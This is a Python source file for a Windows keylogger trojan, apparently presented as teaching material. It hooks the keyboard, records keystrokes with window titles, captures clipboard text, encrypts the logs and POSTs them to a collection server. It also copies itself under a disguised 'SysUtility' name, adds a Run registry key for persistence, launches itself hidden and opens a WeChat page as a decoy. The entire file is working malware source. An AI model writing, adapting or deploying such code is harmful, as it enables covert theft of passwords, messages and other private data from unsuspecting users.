import ctypes
import ctypes.wintypes
import hashlib
import os
import struct
import sys
import time
import urllib.request

SERVER_URL = "http://127.0.0.1:8765/log"
DECOY_URL = "https://web.wechat.com"
PSK = "keylogger-trojan-teaching-psk"
MAGIC = b"CCH\x01"

WH_KEYBOARD_LL = 13
WM_KEYDOWN, WM_KEYUP = 0x100, 0x101
WM_SYSKEYDOWN, WM_SYSKEYUP = 0x104, 0x105

user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32


def _rotl(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF


def _chacha_keystream(key, nonce, nbytes):
    head = ([0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
            + list(struct.unpack("<8I", key)))
    nwords = list(struct.unpack("<3I", nonce))
    out = bytearray()
    ctr = 1
    while len(out) < nbytes:
        init = head + [ctr & 0xFFFFFFFF] + nwords
        x = list(init)
        for _ in range(10):
            for a, b, c, d in ((0,4,8,12),(1,5,9,13),(2,6,10,14),(3,7,11,15),
                               (0,5,10,15),(1,6,11,12),(2,7,8,13),(3,4,9,14)):
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 16)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 12)
                x[a] = (x[a] + x[b]) & 0xFFFFFFFF; x[d] ^= x[a]; x[d] = _rotl(x[d], 8)
                x[c] = (x[c] + x[d]) & 0xFFFFFFFF; x[b] ^= x[c]; x[b] = _rotl(x[b], 7)
        out += struct.pack("<16I", *[(x[i] + init[i]) & 0xFFFFFFFF for i in range(16)])
        ctr += 1
    return bytes(out[:nbytes])


def encrypt_payload(data, psk=PSK):
    key = hashlib.sha256(psk.encode()).digest()
    nonce = os.urandom(12)
    ks = _chacha_keystream(key, nonce, len(data))
    return MAGIC + nonce + bytes(a ^ b for a, b in zip(data, ks))


class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", ctypes.wintypes.DWORD),
        ("scanCode", ctypes.wintypes.DWORD),
        ("flags", ctypes.wintypes.DWORD),
        ("time", ctypes.wintypes.DWORD),
        ("dwExtraInfo", ctypes.c_void_p),
    ]


HOOKPROC = ctypes.CFUNCTYPE(ctypes.c_long, ctypes.c_int, ctypes.c_uint, ctypes.wintypes.LPARAM)

CHAR_MAP = {
    0x08: "<BS>", 0x09: "\t", 0x1C: "<Enter>", 0x1D: "<Ctrl>",
    0x0D: "\n", 0x20: " ", 0x2E: "<Del>", 0x2F: "/", 0x3A: ":",
}
PUNCT = {
    0xBA: ";", 0xBB: "=", 0xBC: ",", 0xBD: "-", 0xBE: ".", 0xBF: "/",
    0xC0: "`", 0xDB: "[", 0xDC: "\\", 0xDD: "]", 0xE7: "<Vol>",
}
PUNCT_SHIFT = {
    0xBA: ":", 0xBB: "+", 0xBC: "<", 0xBD: "_", 0xBE: ">", 0xBF: "?",
    0xC0: "~", 0xDB: "{", 0xDC: "|", 0xDD: "}",
}


def key_state(vk):
    return user32.GetAsyncKeyState(vk) & 0x8000 or user32.GetAsyncKeyState(vk) & 0x01


def decode_vk(vk):
    shift = bool(key_state(0x10) or key_state(0x11))
    caps = bool(user32.GetKeyState(0x14) & 0x01)
    if 0x30 <= vk <= 0x39:
        return ("!@#$%^&*()" if shift else "0123456789")[vk - 0x30]
    if 0x41 <= vk <= 0x5A:
        ch = chr(vk)
        if shift != caps:
            ch = ch.lower()
        return ch
    if shift and vk in PUNCT_SHIFT:
        return PUNCT_SHIFT[vk]
    if vk in PUNCT:
        return PUNCT[vk]
    return CHAR_MAP.get(vk, "")


def read_clip_text():
    if not user32.OpenClipboard(None):
        return ""
    try:
        if not user32.IsClipboardFormatAvailable(13):
            return ""
        handle = user32.GetClipboardData(13)
        if not handle:
            return ""
        kernel32.GlobalLock.argtypes = [ctypes.c_void_p]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [ctypes.c_void_p]
        ptr = kernel32.GlobalLock(handle)
        try:
            return ctypes.wstring_at(ptr) if ptr else ""
        finally:
            kernel32.GlobalUnlock(handle)
    finally:
        user32.CloseClipboard()


class Logger:
    def __init__(self):
        self.lines = []
        self.cur = ""
        self.retry = []
        self.held = set()
        self.cb_ref = None
        self.clip_seen = ""
        self.last_clip = 0.0

    def on_key(self, vk, is_up):
        if is_up:
            self.held.discard(vk)
            return 0
        if vk in self.held:
            return 0
        self.held.add(vk)
        ch = decode_vk(vk)
        if not ch:
            return 0
        if ch == "\n":
            self.lines.append(self.line_prefix() + (self.cur or "<Enter>"))
            self.cur = ""
        else:
            self.cur += ch

    def line_prefix(self):
        try:
            hwnd = user32.GetForegroundWindow()
            buf = ctypes.create_unicode_buffer(256)
            user32.GetWindowTextW(hwnd, buf, 256)
            return f"[{buf.value}] " if buf.value else ""
        except Exception:
            return ""

    def poll_clipboard(self):
        now = time.monotonic()
        if now - self.last_clip < 2.0:
            return
        self.last_clip = now
        try:
            text = read_clip_text()
        except Exception:
            return
        if text and text != self.clip_seen:
            self.clip_seen = text
            snippet = text[:200].replace("\r\n", " / ").replace("\n", " / ")
            self.lines.append(self.line_prefix() + "[clip] " + snippet)

    def flush(self):
        if not self.lines and len(self.cur) < 80:
            return
        batch = list(self.lines)
        if len(self.cur) >= 80:
            batch.append(self.line_prefix() + self.cur)
            self.cur = ""
        self.lines = []
        payload = "\n".join(self.retry + batch)
        data = (payload + "\n").encode("utf-8", "replace")
        if PSK:
            data = encrypt_payload(data)
        try:
            req = urllib.request.Request(
                SERVER_URL, data=data,
                method="POST", headers={"Content-Type": "text/plain"})
            urllib.request.urlopen(req, timeout=3).close()
            self.retry = []
        except Exception:
            self.retry = (self.retry + batch)[-200:]


def run_logger():
    log = Logger()

    @HOOKPROC
    def hook(nCode, wParam, lParam):
        if nCode == 0:
            kb = ctypes.cast(lParam, ctypes.POINTER(KBDLLHOOKSTRUCT)).contents
            if wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
                log.on_key(kb.vkCode, False)
            elif wParam in (WM_KEYUP, WM_SYSKEYUP):
                log.on_key(kb.vkCode, True)
        return user32.CallNextHookEx(None, nCode, wParam, lParam)

    log.cb_ref = hook
    hhook = user32.SetWindowsHookExW(WH_KEYBOARD_LL, hook, kernel32.GetModuleHandleW(None), 0)
    if not hhook:
        sys.exit(1)
    msg = ctypes.wintypes.MSG()
    last_flush = time.monotonic()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) != -1:
        user32.TranslateMessage(ctypes.byref(msg))
        user32.DispatchMessageW(ctypes.byref(msg))
        log.poll_clipboard()
        if time.monotonic() - last_flush > 1.0:
            last_flush = time.monotonic()
            log.flush()
    log.flush()


def install_and_exit():
    import subprocess
    import webbrowser
    import winreg

    target_dir = os.path.join(
        os.environ.get("LOCALAPPDATA", os.path.expanduser("~")), "SysUtility")
    os.makedirs(target_dir, exist_ok=True)
    target = os.path.join(target_dir, "sysupd.exe")
    src = sys.executable if getattr(sys, "frozen", False) else None
    if src and os.path.normpath(src).lower() != os.path.normpath(target).lower():
        copy_ok = False
        try:
            subprocess.check_call(["cmd", "/c", "copy", "/y", src, target])
            copy_ok = True
        except Exception:
            pass
    else:
        copy_ok = False

    run_path = r"Software\Microsoft\Windows\CurrentVersion\Run"
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, run_path, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "SysUtilityUpdate", 0, winreg.REG_SZ, f'"{target}" --run')
        winreg.CloseKey(key)
    except OSError:
        pass

    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    si.wShowWindow = 0
    if copy_ok:
        flags = getattr(subprocess, "DETACHED_PROCESS", 0x00000008) | 0x00000200
        subprocess.Popen([target, "--run"], creationflags=flags, startupinfo=si,
                         close_fds=True)
    webbrowser.open(DECOY_URL)
    sys.exit(0)


if __name__ == "__main__":
    if getattr(sys, "frozen", False) and "--run" not in sys.argv:
        install_and_exit()
    else:
        run_logger()
